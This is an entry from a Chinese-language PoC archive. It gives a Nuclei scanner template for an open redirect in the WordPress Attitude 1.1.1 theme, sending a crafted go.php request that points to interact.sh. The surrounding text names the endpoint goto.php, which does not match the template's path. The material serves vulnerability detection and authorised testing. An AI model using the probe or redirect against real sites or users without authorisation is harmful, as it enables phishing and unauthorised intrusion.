---
title: 'attitude-theme-open-redirect: WordPress Attitude 1.1.1 - Open Redirect'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress Attitude
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/attitude-theme-open-redirect.yaml
biupoc_url: https://poc.biu.life/ti/kbP0VWNJTdNPEPDNs3Cz7uoVEcDZOmVCeaU0o_E9RvjR2yovkD29EyCqAYQURDCy9boPkIy_OfBjxDzTAe3Dy056l4CK4WOKEx6H1NTFuNB9
references:
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/attitude-theme-open-redirect.yaml
- https://github.com/mohammedshine/VULN_CHEATSHEETS/blob/master/Wordpress%20Attitude%20themes%20Open%20Redirect.md
- https://cxsecurity.com/issue/WLB-2020030185
- https://cxsecurity.com/cwe/CWE-601
---

# attitude-theme-open-redirect: WordPress Attitude 1.1.1 - Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/kbP0VWNJTdNPEPDNs3Cz7uoVEcDZOmVCeaU0o_E9RvjR2yovkD29EyCqAYQURDCy9boPkIy_OfBjxDzTAe3Dy056l4CK4WOKEx6H1NTFuNB9) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress Attitude
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Attitude theme 1.1.1 contains an open redirect vulnerability via the goto.php endpoint. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: attitude-theme-open-redirect

info:
  name: WordPress Attitude 1.1.1 - Open Redirect
  author: 0x_Akoko
  severity: medium
  description: WordPress Attitude theme 1.1.1 contains an open redirect vulnerability via the goto.php endpoint. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://cxsecurity.com/issue/WLB-2020030185
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-601
  metadata:
    max-request: 1
  tags: wordpress,wp-theme,redirect,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/themes/Attitude/go.php?https://interact.sh/"

    matchers:
      - type: regex
        regex:
          - '(?m)^(?:Location\s*?:\s*?)(?:https?://|//)?(?:[a-zA-Z0-9\-_\.@]*)interact\.sh.*$'
        part: header
# digest: 4a0a00473045022100cb97ad7f4e3cb7e0c06cd98ad921d8b9ef8f56fb1d57aab1447863e196f52993022070121d1442e83cea40b68a5849e16ecd947af524619f5893364df31ad1aa5692:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_attitude-theme-open-redirect-wordpress-attitude-1-1-1-open-redirect.yaml`](../../pocs/2025/2025_attitude-theme-open-redirect-wordpress-attitude-1-1-1-open-redirect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/attitude-theme-open-redirect.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/attitude-theme-open-redirect.yaml
- https://github.com/mohammedshine/VULN_CHEATSHEETS/blob/master/Wordpress%20Attitude%20themes%20Open%20Redirect.md
- https://cxsecurity.com/issue/WLB-2020030185
- https://cxsecurity.com/cwe/CWE-601
